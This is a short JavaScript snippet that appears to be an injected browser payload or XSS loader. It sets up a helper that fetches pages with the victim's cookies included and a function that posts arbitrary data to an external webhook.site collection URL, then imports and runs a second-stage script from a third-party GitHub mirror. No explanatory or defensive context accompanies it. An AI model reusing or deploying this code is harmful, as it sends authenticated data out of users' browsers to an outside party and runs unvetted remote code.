window.__X = {
  w: 'https://webhook.site/5351d616-9e02-4071-a1fc-b9e0c884acc9',
  ex: (o) => { try { fetch(window.__X.w, { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }); } catch (e) {} },
  g: async (u, opt) => { try { const r = await fetch(u, Object.assign({ credentials: 'include' }, opt || {})); return { s: r.status, t: await r.text() }; } catch (e) { return { s: 0, t: '' }; } }
};
import('https://raw.githack.com/henkio/ubbx/main/s2.js?t=' + Date.now()).catch(e => __X.ex({ err: 'import', m: String(e) }));
